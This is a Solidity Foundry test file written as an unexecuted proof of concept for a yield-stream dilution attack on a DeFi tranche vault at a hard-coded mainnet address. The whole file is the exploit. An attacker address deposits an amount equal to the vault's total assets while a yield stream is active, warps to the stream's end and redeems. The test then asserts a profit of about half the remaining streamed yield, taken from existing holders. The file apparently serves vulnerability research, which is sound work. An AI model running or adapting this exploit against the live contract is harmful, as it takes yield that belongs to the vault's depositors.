// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "forge-std/Test.sol";

interface IERC20M {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ITrancheM {
    function asset() external view returns (address);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
    function unaccruedYield() external view returns (uint256);
    function decimals() external view returns (uint8);
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function yieldStreamEnd() external view returns (uint48);
    function directWithdrawEnabled() external view returns (bool);
}

/// @title Mezzanine Tranche #0 — yield-stream dilution PoC (UNEXECUTED)
/// @notice Hypothesis: while a notifyYield stream is active, totalAssets() excludes the
///         unvested part; a large deposit made mid-stream mints shares at the pre-stream
///         price and therefore captures a pro-rata slice of the remaining streamed yield
///         from existing holders once the stream vests.
/// Run: forge test --fork-url $ETH_RPC --match-contract MezzanineStreamPoC -vv
contract MezzanineStreamPoC is Test {
    ITrancheM constant T = ITrancheM(0x6f5d94dc0c8bbf052abf024259d087da45ad96a1);

    address attacker = address(0xBEEF02);

    function test_stream_dilution() public {
        assertTrue(T.directWithdrawEnabled(), "tranche must be in direct ERC4626 mode");
        uint256 unaccrued = T.unaccruedYield();
        assertGt(unaccrued, 0, "no active yield stream");

        uint256 A = T.totalAssets();
        uint8 dec = T.decimals();
        IERC20M mzusd = IERC20M(T.asset());

        // attacker enters mid-stream with a deposit equal to the whole tranche NAV
        uint256 D = A;
        deal(address(mzusd), attacker, D);

        vm.startPrank(attacker);
        mzusd.approve(address(T), type(uint256).max);
        uint256 shares = T.deposit(D, attacker);
        vm.stopPrank();

        // warp to the end of the yield stream
        uint256 end = uint256(T.yieldStreamEnd());
        if (end > block.timestamp) vm.warp(end + 1);

        vm.prank(attacker);
        uint256 out = T.redeem(shares, attacker, attacker);

        emit log_named_uint("deposit (MZUSD)", D);
        emit log_named_uint("redeem  (MZUSD)", out);
        emit log_named_uint("unaccrued yield captured (MZUSD)", out > D ? out - D : 0);

        // expected capture ~= unaccrued * D / (A + D)  (half the stream for D = A)
        assertGt(out, D, "attacker must profit from the streaming yield");
        assertApproxEqRel(out - D, unaccrued / 2, 0.05e18, "capture ~= half the remaining stream");
    }
}
